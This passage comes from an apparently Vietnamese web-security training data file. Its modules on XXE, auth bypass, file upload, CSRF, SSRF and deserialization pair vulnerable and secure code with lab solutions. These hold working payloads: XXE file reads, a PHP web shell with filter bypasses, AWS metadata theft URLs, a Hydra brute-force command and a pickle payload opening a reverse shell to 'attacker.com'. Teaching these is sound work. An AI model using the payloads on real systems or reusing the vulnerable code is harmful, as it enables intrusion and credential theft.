      'Sử dụng JSON thay vì XML nếu có thể',
      'Cập nhật XML parsers',
      'Input validation',
    ],
    examples: [
      {
        title: 'XML Parser',
        vulnerableCode: `from lxml import etree

@app.route('/api/xml', methods=['POST'])
def parse_xml():
    xml_data = request.data
    # ❌ DTD and external entities enabled
    parser = etree.XMLParser()
    tree = etree.fromstring(xml_data, parser)
    return etree.tostring(tree).decode()`,
        secureCode: `from lxml import etree
from defusedxml import ElementTree

@app.route('/api/xml', methods=['POST'])
def parse_xml():
    xml_data = request.data
    # ✅ Use defusedxml - blocks DTD, entities
    try:
        tree = ElementTree.fromstring(xml_data)
        return etree.tostring(tree).decode()
    except ElementTree.ParseError:
        return 'Invalid XML', 400`,
        explanation: 'defusedxml blocks DTD processing và external entities by default, ngăn chặn XXE attacks.',
        exploitExample: `# Read file
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>

# SSRF
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<data>&xxe;</data>

# Billion Laughs DoS
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<data>&lol4;</data>`,
      },
    ],
    relatedTools: ['Burp Suite', 'XXEinjector', 'OWASP ZAP'],
    labs: [
      {
        id: 'xxe-lab-1',
        title: 'XXE Lab 1: XXE File Read',
        difficulty: 'Intermediate',
        category: 'XXE',
        description: 'Khai thác XXE trong API endpoint nhận XML input.',
        objective: 'Đọc /etc/passwd thông qua XXE.',
        hints: [
          'Gửi XML payload với DOCTYPE declaration',
          'Định nghĩa external entity trỏ đến file:///etc/passwd',
          'Reference entity trong XML body',
        ],
        solution: `POST /api/xml
Content-Type: application/xml

<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<data>&xxe;</data>`,
        tools: ['Burp Suite', 'curl'],
        steps: [
          'Identify XML-accepting endpoint',
          'Send normal XML request',
          'Add DOCTYPE with external entity',
          'Reference entity in body',
          'Read response for file contents',
        ],
      },
    ],
    references: [
      { title: 'OWASP XXE', url: 'https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing' },
      { title: 'PortSwigger XXE', url: 'https://portswigger.net/web-security/xxe' },
    ],
  },
  // === 9. AUTH BYPASS ===
  {
    id: 'auth-bypass',
    title: 'Authentication Bypass',
    icon: 'Unlock',
    category: 'Authentication',
    severity: 'Critical',
    owaspRef: 'A07:2021 - Identification and Authentication Failures',
    description: 'Authentication bypass cho phép attacker truy cập hệ thống mà không cần credentials hợp lệ. Bao gồm: weak passwords, broken session management, credential stuffing.',
    howItWorks: `Nhiều cách bypass authentication:
1. Default/weak credentials (admin:admin)
2. SQL Injection trong login form
3. Broken session management (predictable tokens)
4. JWT manipulation
5. Password reset flaws
6. Brute-force attacks`,
    impact: [
      'Truy cập trái phép vào hệ thống',
      'Impersonate other users hoặc admin',
      'Truy cập dữ liệu nhạy cảm',
      'Thay đổi cấu hình hệ thống',
      'Full system compromise',
    ],
    prevention: [
      'Multi-factor authentication (MFA)',
      'Strong password policies',
      'Account lockout sau n lần thất bại',
      'Secure session management',
      'Rate limiting trên login endpoints',
    ],
    examples: [
      {
        title: 'JWT Authentication Bypass',
        vulnerableCode: `import jwt

@app.route('/api/admin')
def admin_panel():
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    # ❌ Algorithm not specified - allows 'none' algorithm
    data = jwt.decode(token, options={"verify_signature": False})
    if data.get('role') == 'admin':
        return get_admin_data()
    return 'Forbidden', 403`,
        secureCode: `import jwt

@app.route('/api/admin')
def admin_panel():
    token = request.headers.get('Authorization', '').replace('Bearer ', '')
    try:
        # ✅ Specify algorithm, verify signature
        data = jwt.decode(token, app.config['SECRET_KEY'], algorithms=['HS256'])
        if data.get('role') == 'admin':
            return get_admin_data()
        return 'Forbidden', 403
    except jwt.InvalidTokenError:
        return 'Invalid token', 401`,
        explanation: 'Luôn verify JWT signature và chỉ định allowed algorithms để ngăn algorithm confusion attacks.',
        exploitExample: `# JWT with "none" algorithm
# Original JWT payload: {"user":"john","role":"user"}
# Modify to: {"user":"john","role":"admin"}
# Set algorithm to "none"
# Remove signature

# Using jwt_tool:
python3 jwt_tool.py <JWT> -T  (Tamper)

# Brute-force login with Hydra:
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-post-form "/login:username=^USER^&password=^PASS^:Invalid"

# Credential stuffing:
# Use leaked credentials databases`,
      },
    ],
    relatedTools: ['Hydra', 'Burp Suite', 'jwt_tool', 'John the Ripper'],
    labs: [
      {
        id: 'auth-lab-1',
        title: 'Auth Lab 1: Brute-Force Login',
        difficulty: 'Beginner',
        category: 'Authentication',
        description: 'Sử dụng Hydra để brute-force login form.',
        objective: 'Tìm credentials của admin account.',
        hints: [
          'Default username thường là "admin"',
          'Sử dụng wordlist rockyou.txt',
          'Quan sát response khi login thất bại',
        ],
        solution: `hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-post-form "/login:username=^USER^&password=^PASS^:Invalid credentials" -V -f`,
        tools: ['Hydra', 'Burp Suite Intruder'],
        steps: [
          'Phân tích login form (action, method, parameters)',
          'Thử default credentials: admin/admin, admin/password',
          'Xác định error message khi login fail',
          'Chạy Hydra với rockyou.txt',
          'Login với credentials tìm được',
        ],
      },
    ],
    references: [
      { title: 'OWASP Authentication Cheatsheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html' },
      { title: 'PortSwigger Authentication', url: 'https://portswigger.net/web-security/authentication' },
    ],
  },
  // === 10. FILE UPLOAD ===
  {
    id: 'file-upload',
    title: 'Unrestricted File Upload',
    icon: 'Upload',
    category: 'Input Validation',
    severity: 'Critical',
    owaspRef: 'A04:2021 - Insecure Design',
    description: 'File Upload vulnerabilities cho phép attacker upload file độc hại (web shell, malware) lên server. Nếu file được thực thi, attacker có thể chiếm quyền server.',
    howItWorks: `1. Ứng dụng cho phép upload file (avatar, document, etc.)
2. Không validate file type, content, hoặc extension
3. File được lưu ở location có thể truy cập web
4. Attacker upload web shell (file .php, .jsp, .py)
5. Truy cập web shell qua URL → Remote Code Execution`,
    impact: [
      'Remote Code Execution',
      'Web Shell → Full server control',
      'Malware distribution',
      'Defacement',
      'Denial of Service (upload file lớn)',
    ],
    prevention: [
      'Validate file type (content-based, not just extension)',
      'Rename uploaded files',
      'Store outside web root',
      'Scan with antivirus',
      'Set strict file size limits',
      'Disable execution permissions on upload directory',
    ],
    examples: [
      {
        title: 'Avatar Upload',
        vulnerableCode: `@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['avatar']
    # ❌ No validation - any file type accepted
    filename = file.filename
    file.save(os.path.join('static/uploads', filename))
    return f'Uploaded: /static/uploads/{filename}'`,
        secureCode: `import uuid
from werkzeug.utils import secure_filename

ALLOWED_EXTENSIONS = {'png', 'jpg', 'jpeg', 'gif'}
MAX_SIZE = 2 * 1024 * 1024  # 2MB

def allowed_file(filename):
    return '.' in filename and \\
           filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

@app.route('/upload', methods=['POST'])
def upload():
    file = request.files['avatar']
    
    # ✅ Validate extension
    if not allowed_file(file.filename):
        return 'Invalid file type', 400
    
    # ✅ Validate content type (magic bytes)
    header = file.read(4)
    file.seek(0)
    if header[:2] != b'\\xff\\xd8' and header[:4] != b'\\x89PNG':
        return 'Invalid file content', 400
    
    # ✅ Generate random filename
    ext = file.filename.rsplit('.', 1)[1].lower()
    filename = f"{uuid.uuid4().hex}.{ext}"
    
    # ✅ Save outside web root
    file.save(os.path.join('/var/uploads', filename))
    return f'Uploaded successfully'`,
        explanation: 'Validate cả extension VÀ content (magic bytes). Rename file và lưu ngoài web root.',
        exploitExample: `# PHP Web Shell
<?php system($_GET['cmd']); ?>
# Save as shell.php, upload, access: /uploads/shell.php?cmd=whoami

# Bypass extension filter
shell.php.jpg
shell.php%00.jpg  (null byte)
shell.pHp  (case variation)
shell.php5
shell.phtml

# Bypass content-type
Content-Type: image/jpeg  (with PHP content)

# Double extension
shell.jpg.php

# .htaccess upload (Apache)
AddType application/x-httpd-php .jpg
# Then upload shell.jpg with PHP code`,
      },
    ],
    relatedTools: ['Burp Suite', 'Weevely', 'Metasploit'],
    labs: [
      {
        id: 'upload-lab-1',
        title: 'Upload Lab 1: Web Shell Upload',
        difficulty: 'Intermediate',
        category: 'File Upload',
        description: 'Upload web shell lên server thông qua avatar upload form.',
        objective: 'Có được Remote Code Execution thông qua file upload.',
        hints: [
          'Thử upload file .php thay vì ảnh',
          'Nếu bị chặn, thử bypass extension filter',
          'Tìm URL của uploaded file',
        ],
        solution: `1. Tạo web shell: <?php system($_GET['cmd']); ?>
2. Save as shell.php
3. Upload
4. Access: http://target.com/uploads/shell.php?cmd=id`,
        tools: ['Burp Suite', 'Weevely'],
        steps: [
          'Upload ảnh bình thường, note upload path',
          'Tạo PHP web shell',
          'Upload web shell',
          'Nếu bị chặn, thử bypass techniques',
          'Access web shell URL',
          'Execute commands',
        ],
      },
    ],
    references: [
      { title: 'OWASP File Upload', url: 'https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload' },
      { title: 'HackTricks - File Upload', url: 'https://book.hacktricks.xyz/pentesting-web/file-upload' },
    ],
  },
  // === 11. CSRF ===
  {
    id: 'csrf',
    title: 'Cross-Site Request Forgery (CSRF)',
    icon: 'ShieldAlert',
    category: 'Broken Access Control',
    severity: 'Medium',
    owaspRef: 'A01:2021 - Broken Access Control',
    description: 'CSRF ép buộc người dùng đang đăng nhập thực hiện các hành động không mong muốn trên ứng dụng web mà họ mạo danh (ví dụ: đổi mật khẩu, chuyển tiền).',
    howItWorks: `1. Nạn nhân đăng nhập vào ngân hàng (bank.com).
2. Trình duyệt lưu session cookie của bank.com.
3. Attacker lừa nạn nhân truy cập một trang web độc hại (attacker.com).
4. Trang web độc hại có chứa một request ẩn gửi tới bank.com/transfer?amount=1000.
5. Trình duyệt tự động đính kèm session cookie của victim vào request.
6. Ngân hàng xác thực request thành công vì có cookie hợp lệ.`,
    impact: [
      'Thay đổi email/password của tài khoản',
      'Thực hiện giao dịch tài chính trái phép',
      'Thay đổi cấu hình hệ thống (nếu là admin)',
      'Mua hàng, gửi tin nhắn tự động',
    ],
    prevention: [
      'Sử dụng Anti-CSRF Tokens cho các request thay đổi trạng thái',
      'Cấu hình thuộc tính SameSite cho Cookies (Strict hoặc Lax)',
      'Yêu cầu xác thực lại (re-authentication) cho các thao tác nhạy cảm',
      'Kiểm tra Origin / Referer HTTP headers',
    ],
    examples: [
      {
        title: 'Chuyển tiền tự động',
        vulnerableCode: `@app.route('/transfer', methods=['GET'])
def transfer():
    # ❌ VULNERABLE: Dùng GET method và không có CSRF token
    amount = request.args.get('amount')
    to_user = request.args.get('to_user')
    if 'user_id' in session:
        db.execute("UPDATE accounts SET balance = balance - ? WHERE user_id = ?", (amount, session['user_id']))
        return "Transfer successful!"`,
        secureCode: `@app.route('/transfer', methods=['POST'])
@csrf.exempt # Ví dụ framework tự xử lý CSRF
def transfer():
    # ✅ SECURE: Dùng POST, kiểm tra CSRF token
    if not validate_csrf_token(request.form.get('csrf_token')):
        return "Invalid token", 403
    amount = request.form['amount']
    # Thực hiện chuyển tiền...`,
        explanation: 'Sử dụng method POST thay vì GET, thêm tham số ẩn chứa Anti-CSRF Token độc nhất mà attacker không thể đoán được.',
        exploitExample: `# Mã HTML nhúng trên trang của attacker
<form action="http://bank.com/transfer" method="POST" id="csrf-form">
  <input type="hidden" name="to_user" value="attacker">
  <input type="hidden" name="amount" value="1000000">
</form>
<script>
  // Tự động submit form khi nạn nhân mở trang
  document.getElementById('csrf-form').submit();
</script>`,
      },
    ],
    relatedTools: ['Burp Suite', 'OWASP ZAP', 'CSRFTester'],
    labs: [
      {
        id: 'csrf-lab-1',
        title: 'CSRF Lab 2: Basic CSRF',
        difficulty: 'Beginner',
        category: 'CSRF',
        description: 'Bạn là attacker, hãy tạo một trang HTML bắt nạn nhân tự động thay đổi Email của họ thành email của bạn.',
        objective: 'Chiếm quyền tài khoản bằng CSRF.',
        hints: [
          'Tìm URL form đổi email.',
          'Tạo một local HTML file (.html).',
          'Tạo <form> POST ẩn với JS tự động submit.',
        ],
        solution: `Tạo file exploit.html:
<html>
  <body>
    <form action="http://target.com/update-email" method="POST" id="x">
      <input type="hidden" name="email" value="hacker@evil.com" />
    </form>
    <script>document.getElementById('x').submit();</script>
  </body>
</html>
Gửi file này cho nạn nhân đang đăng nhập.`,
        tools: ['Text Editor', 'Browser'],
        steps: [
          'Phân tích request đổi email bằng Burp.',
          'Viết HTML form khai thác.',
          'Kích hoạt form để tự động khai thác nạn nhân.',
        ],
      },
    ],
    references: [
      { title: 'OWASP CSRF', url: 'https://owasp.org/www-community/attacks/csrf' },
    ],
  },
  // === 12. SSRF ===
  {
    id: 'ssrf',
    title: 'Server-Side Request Forgery (SSRF)',
    icon: 'Globe',
    category: 'Injection',
    severity: 'High',
    owaspRef: 'A10:2021 - SSRF',
    description: 'Lỗ hổng SSRF cho phép attacker lạm dụng chức năng của server để đọc/cập nhật tài nguyên nội bộ. Attacker có thể gửi request giả mạo từ chính server bị lỗi.',
    howItWorks: `Ứng dụng cho phép người dùng nhập một URL để server fetch dữ liệu (ví dụ: tải ảnh avatar từ URL, gọi webhook). Nếu thiếu kiểm tra bảo mật, attacker có thể thay thế URL bằng:
- Địa chỉ IP nội bộ (localhost/127.0.0.1)
- Địa chỉ cloud metadata (169.254.169.254)
- Port scan các dịch vụ ẩn từ bên trong server.`,
    impact: [
      'Quét cổng (Port scanning) mạng nội bộ',
      'Đọc các tệp tin hệ thống cục bộ (file:///)',
      'Truy cập Cloud Instance Metadata để lấy thông tin xác thực AWS/GCP',
      'Bypass tường lửa (Firewalls/WAFs)',
      'Remote Code Execution (qua khai thác dịch vụ nội bộ như Redis/Memcached)',
    ],
    prevention: [
      'Whitelist các domain hợp lệ (Allowlist).',
      'Không tin cậy input URL, validate IP không thuộc dải mạng nội bộ.',
      'Vô hiệu hóa các giao thức nguy hiểm (file://, dict://, gopher://).',
      'Chặn server truy cập trực tiếp ra ngoài Internet nếu không cần thiết.',
    ],
    examples: [
      {
        title: 'Cloud Metadata Theft',
        vulnerableCode: `@app.route('/fetch_image')
def fetch_image():
    # ❌ VULNERABLE: Lấy URL bất kỳ và fetch
    url = request.args.get('url')
    response = requests.get(url)
    return response.content`,
        secureCode: `from urllib.parse import urlparse
import socket

@app.route('/fetch_image')
def fetch_image():
    url = request.args.get('url')
    parsed = urlparse(url)
    
    # ✅ SECURE: Kiểm tra scheme và private IP
    if parsed.scheme not in ['http', 'https']:
        return "Invalid scheme", 400
        
    try:
        ip = socket.gethostbyname(parsed.hostname)
        if ip.startswith('127.') or ip.startswith('10.') or ip.startswith('169.254.'):
            return "Local network access blocked", 403
    except:
        pass
        
    response = requests.get(url)
    return response.content`,
        explanation: 'Kiểm tra Protocol (chỉ http/https) và phân giải DNS để cấm truy cập các dải IP nội bộ và IP Cloud Metadata (169.254.x.x).',
        exploitExample: `# Khai thác AWS Metadata (lấy AWS Keys)
http://target.com/fetch_image?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin

# Quét cổng MySQL nội bộ
http://target.com/fetch_image?url=http://localhost:3306

# Đọc file /etc/passwd (Nếu hỗ trợ curl lib)
http://target.com/fetch_image?url=file:///etc/passwd`,
      },
    ],
    relatedTools: ['Burp Suite', 'Gopherus', 'ffuf'],
    labs: [
      {
        id: 'ssrf-lab-1',
        title: 'SSRF Lab 2: AWS Metadata SSRF',
        difficulty: 'Advanced',
        category: 'SSRF',
        description: 'Khai thác lỗ hổng SSRF trong tính năng "Check Website Status" để đánh cắp AWS IAM credentials.',
        objective: 'Đọc secret_access_key từ Cloud Metadata API.',
        hints: [
          'Thử truy cập AWS Metadata Endpoint: http://169.254.169.254/',
          'Dùng thư mục: latest/meta-data/iam/security-credentials/',
        ],
        solution: `Nhập vào Form URL cần check:
http://169.254.169.254/latest/meta-data/iam/security-credentials/

Nếu role hiển thị là "ec2-role":
Truy cập tiếp:
http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-role`,
        tools: ['Browser', 'Burp Suite'],
        steps: [
          'Tìm tính năng lấy nội dung từ URL.',
          'Gửi request đến localhost port thư viện (22, 80).',
          'Khai thác Cloud Metadata endpoint.',
        ],
      },
    ],
    references: [
      { title: 'OWASP SSRF', url: 'https://owasp.org/www-community/attacks/Server_Side_Request_Forgery' },
      { title: 'HackTricks - SSRF', url: 'https://book.hacktricks.xyz/pentesting-web/ssrf-server-side-request-forgery' },
    ],
  },
  // === 13. INSECURE DESERIALIZATION ===
  {
    id: 'deserialization',
    title: 'Insecure Deserialization',
    icon: 'Package',
    category: 'Vulnerable Components',
    severity: 'Critical',
    owaspRef: 'A08:2021 - Software & Data Integrity Failures',
    description: 'Lỗ hổng Deserialization xảy ra khi dữ liệu người dùng cung cấp được deserialize (giải nén từ dạng object) một cách không an toàn. Điều này dẫn đến chèn code, thay đổi logic thay vì dữ liệu.',
    howItWorks: `Serialization là chuyển đổi object (như object trong Java/Python/PHP) thành một chuỗi byte để lưu trữ hoặc truyền tải. Deserialization là quá trình ngược lại. 
Nếu ứng dụng Deserialization một luồng byte mà không kiểm tra độ tin cậy từ người dùng, attacker có thể gửi cấu trúc dữ liệu bị thao túng. Code từ cấu trúc đó có thể được tự động thực thi bởi các "magic methods" hoặc "gadget chains" của ngôn ngữ.`,
    impact: [
      'Remote Code Execution (Phố biến nhất - RCE)',
      'Thay đổi quyền hạn (Ví dụ đổi role=user thành role=admin)',
      'Tấn công Từ chối Dịch vụ (DOS) do khai báo object khổng lồ',
      'Đọc/Ghi file tùy ý.',
    ],
    prevention: [
      'Tránh deserialize luồng dữ liệu không tin cậy nếu có thể.',
      'Sử dụng các định dạng data an toàn như JSON, XML thay cho Native Serialization.',
      'Mã hóa hoặc ký điện tử (HMAC/JWT) serialized data.',
      'Áp dụng Strict Type Validation trước khi giải mã.',
    ],
    examples: [
      {
        title: 'PHP Object Injection',
        vulnerableCode: `<?php
// ❌ VULNERABLE: Sử dụng hàm unserialize() với cookie từ người dùng
class User {
    public $username;
    public $role;
}

if(isset($_COOKIE['session'])) {
    $user = unserialize(base64_decode($_COOKIE['session']));
    if($user->role === 'admin') {
        echo "Welcome Admin!";
    }
}
?>`,
        secureCode: `<?php
// ✅ SECURE: Sử dụng JSON thay vì native serialization
if(isset($_COOKIE['session'])) {
    $data = json_decode(base64_decode($_COOKIE['session']), true);
    if(isset($data['role']) && $data['role'] === 'admin') {
         // Lưu ý: Vẫn cần JWT/HMAC để chống giả mạo cookie JSON, 
         // nhưng JSON an toàn với lỗi Deserialization
    }
}
?>`,
        explanation: 'JSON không chứa các class constructors. Native Serialization chứa class definitions và có thể lạm dụng các hàm hủy (destructor __destruct) để chạy lệnh hệ thống.',
        exploitExample: `# Payload Base64 của PHP Object (thay đổi 'user' thành 'admin'):
O:4:"User":2:{s:8:"username";s:4:"test";s:4:"role";s:5:"admin";}

# Trong payload bị khai thác (Kích hoạt Object Injection có chứa Log class):
O:3:"Log":1:{s:8:"filename";s:9:"shell.php";}
// Nó sẽ tạo ra file shell.php thông qua constructor của class Log trên hệ thống.`,
      },
    ],
    relatedTools: ['ysoserial', 'PHPGGC', 'Burp Suite'],
    labs: [
      {
        id: 'deserialization-lab-1',
        title: 'Deserialization Lab 1: Python Pickle RCE',
        difficulty: 'Expert',
        category: 'Insecure Deserialization',
        description: 'Ứng dụng Flask sử dụng thư viện Pickle của Python để lưu session.',
        objective: 'Tạo một payload Pickle Base64 để chạy lệnh (RCE) trên server.',
        hints: [
          'Pickle Python hỗ trợ phương thức __reduce__ chuyên để chạy lệnh (os.system).',
          'Tạo script Python ở máy ngoài để dump payload chứa os.system.',
          'Gửi payload đó qua cookie/session.',
        ],
        solution: `Tạo payload bằng Python:
import pickle
import base64
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ('nc attacker.com 4444 -e /bin/sh',))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload)

Gán payload này thay cho cookie hiện tại.`,
        tools: ['Python', 'Burp Suite'],
        steps: [
          'Nhận dạng ứng dụng sử dụng Pickle base64 (ví dụ prefix gASV).',
          'Viết script compile payload chứa reverse shell.',
          'Gửi payload vào ứng dụng.',
        ],
      },
    ],
    references: [
      { title: 'OWASP Deserialization', url: 'https://owasp.org/www-community/vulnerabilities/Deserialization_of_untrusted_data' },
    ],
  },
  {
    id: 'docker-orchestration',
    title: 'Container Orchestration',
    icon: 'Box',
    description: 'Quản lý và tấn công các ứng dụng web phức tạp được cô lập trong môi trường Docker Container.',
    category: 'Advanced Labs',
    severity: 'Critical',
    owaspRef: 'A06:2021-Vulnerable and Outdated Components',
    impact: ['Cung cấp môi trường thực chiến toàn diện với các lỗ hổng thực tế phức tạp.'],
    howItWorks: 'Backend Python sử dụng docker-py để spin-up tự động một container mới. Mỗi container được cấp phát một cổng ngẫu nhiên trên host. Người dùng kết nối tới cổng này để thực hiện tấn công như một trang web độc lập. Người dùng có thể Tear down (hủy) container sau khi thực hành xong.',
    prevention: [
      'Tránh chạy container với quyền root.',
      'Sử dụng các images chính thức và cập nhật thường xuyên.',
      'Giới hạn tài nguyên (CPU/RAM) cho mỗi container để tránh DoS.'
    ],
    examples: [
      {
        title: "DVWA (Damn Vulnerable Web App)",
        vulnerableCode: "",
        secureCode: "",
        explanation: "Một ứng dụng web PHP/MySQL cực kỳ nổi tiếng, chứa đầy rẫy các lỗ hổng cơ bản đến nâng cao.",
        exploitExample: "$ docker run -d -p 80:80 vulnerables/web-dvwa"
      }
    ],
    relatedTools: ['Docker', 'Burp Suite', 'Nmap', 'Metasploit'],
    labs: [
      {
        id: 'docker-orchestrator',
        title: 'Docker Orchestrator: Labs Management',
        difficulty: 'Intermediate',
        category: 'Container Orchestration',
        description: 'Sử dụng hệ thống tự động để spin-up các môi trường thực tế như DVWA hay Juice Shop.',
        objective: 'Khởi tạo một container mục tiêu và truy cập vào ứng dụng bảo mật đó.',
        tools: ['Docker API', 'Browser'],
        hints: [
          'Chỉ cần bấm nút "Spin Up Target" và đợi vài giây.',
          'Khi Container chạy, truy cập đường dẫn được cấp để bắt đầu thực hành.'
        ],
        steps: [
          'Click vào "Open Interactive Lab Environment".',
          'Chọn mục tiêu và nhấn "Spin Up Target".',
          'Kết nối tới IP/Port được cung cấp.'
        ],
        solution: 'Không có giải pháp cụ thể. Mục đích là tạo môi trường mục tiêu.'
      }
    ],
    references: []
  }
];

export const owaspTop10_2021 = [
  { rank: 1, id: 'A01', title: 'Broken Access Control', relatedModules: ['idor', 'lfi'] },
  { rank: 2, id: 'A02', title: 'Cryptographic Failures', relatedModules: [] },
  { rank: 3, id: 'A03', title: 'Injection', relatedModules: ['sqli', 'xss', 'cmdi'] },
  { rank: 4, id: 'A04', title: 'Insecure Design', relatedModules: ['file-upload'] },
  { rank: 5, id: 'A05', title: 'Security Misconfiguration', relatedModules: ['xxe'] },
  { rank: 6, id: 'A06', title: 'Vulnerable & Outdated Components', relatedModules: [] },
  { rank: 7, id: 'A07', title: 'Identification & Authentication Failures', relatedModules: ['auth-bypass'] },
  { rank: 8, id: 'A08', title: 'Software & Data Integrity Failures', relatedModules: [] },
  { rank: 9, id: 'A09', title: 'Security Logging & Monitoring Failures', relatedModules: [] },
  { rank: 10, id: 'A10', title: 'SSRF', relatedModules: ['ssrf'] },
];

export const methodologies = [
  {
    name: 'Pentesting Web Application Methodology',
    phases: [
      {
        phase: '1. Reconnaissance',
        description: 'Thu thập thông tin về target',
        tools: ['Nmap', 'Gobuster', 'Nikto', 'WhatWeb', 'theHarvester'],
        tasks: [
          'Port scanning & service detection',
          'Directory/file enumeration',
          'Technology fingerprinting',
          'Subdomain enumeration',
          'Email harvesting',
        ],
      },
      {
        phase: '2. Scanning & Enumeration',
        description: 'Tìm kiếm điểm yếu và lỗ hổng',
        tools: ['Nmap NSE', 'Nikto', 'WPScan', 'OWASP ZAP'],
        tasks: [
          'Vulnerability scanning',
          'Web application scanning',
          'CMS-specific scanning',
          'API endpoint discovery',
        ],
      },
      {
        phase: '3. Exploitation',
        description: 'Khai thác lỗ hổng tìm được',
        tools: ['SQLMap', 'Metasploit', 'Burp Suite', 'BeEF'],
        tasks: [
          'SQL Injection exploitation',
          'XSS exploitation',
          'Authentication bypass',
          'File upload exploitation',
          'Command injection',
        ],
      },
      {
        phase: '4. Post-Exploitation',
        description: 'Duy trì access và mở rộng tấn công',
        tools: ['LinPEAS', 'Chisel', 'Metasploit'],
        tasks: [
          'Privilege escalation',
          'Lateral movement',
          'Data exfiltration',
          'Persistence mechanisms',
          'Pivoting to internal network',
        ],
      },
      {
        phase: '5. Reporting',
        description: 'Ghi chép và báo cáo kết quả',
        tools: ['CherryTree', 'Markdown'],
        tasks: [
          'Document findings with evidence',
          'Risk assessment & scoring',
          'Remediation recommendations',
          'Executive summary',
        ],
      },
    ],
  },
];
